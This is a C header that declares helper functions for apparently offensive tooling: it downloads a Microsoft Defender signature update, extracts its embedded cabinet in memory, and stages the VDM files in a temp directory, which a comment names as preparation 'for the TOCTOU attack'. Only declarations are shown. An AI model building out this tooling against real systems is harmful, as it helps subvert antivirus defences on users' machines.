#pragma once
#include "common.h"

// Per-file extracted cabinet entry. Linked list — last node has next == NULL.
typedef struct _CAB_FILE {
    char              szName[MAX_PATH];   // filename from cabinet (ASCII)
    PBYTE             pData;              // file contents
    DWORD             cbData;             // file size
    struct _CAB_FILE* next;
} CAB_FILE;

// Download the latest Defender signature update package, parse the embedded
// cabinet, and return the extracted files as a linked list.
// Caller must call FreeCabFiles() on success.
BOOL DownloadDefenderUpdate(CAB_FILE** ppFiles);

// Parse PE .rsrc section to locate embedded cabinet data.
// pPE points to the mapped PE, cbPE is its size.
// On success, *ppCab and *pcbCab point into pPE at the cabinet offset.
BOOL ParsePEResourceCab(PBYTE pPE, DWORD cbPE, PBYTE* ppCab, DWORD* pcbCab);

// Extract cabinet in-memory using FDI API. Returns a linked list of files.
// Caller must call FreeCabFiles().
BOOL ExtractCabinetInMemory(PBYTE pCab, DWORD cbCab, CAB_FILE** ppFiles);

// Stage extracted VDM files into a temp directory for the TOCTOU attack.
// Each file in pFiles is written into wszOutDir with its real cabinet name.
BOOL PrepareUpdateDirectory(CAB_FILE* pFiles, WCHAR* wszOutDir);

// Free a linked list of CAB_FILE entries.
void FreeCabFiles(CAB_FILE* pFiles);
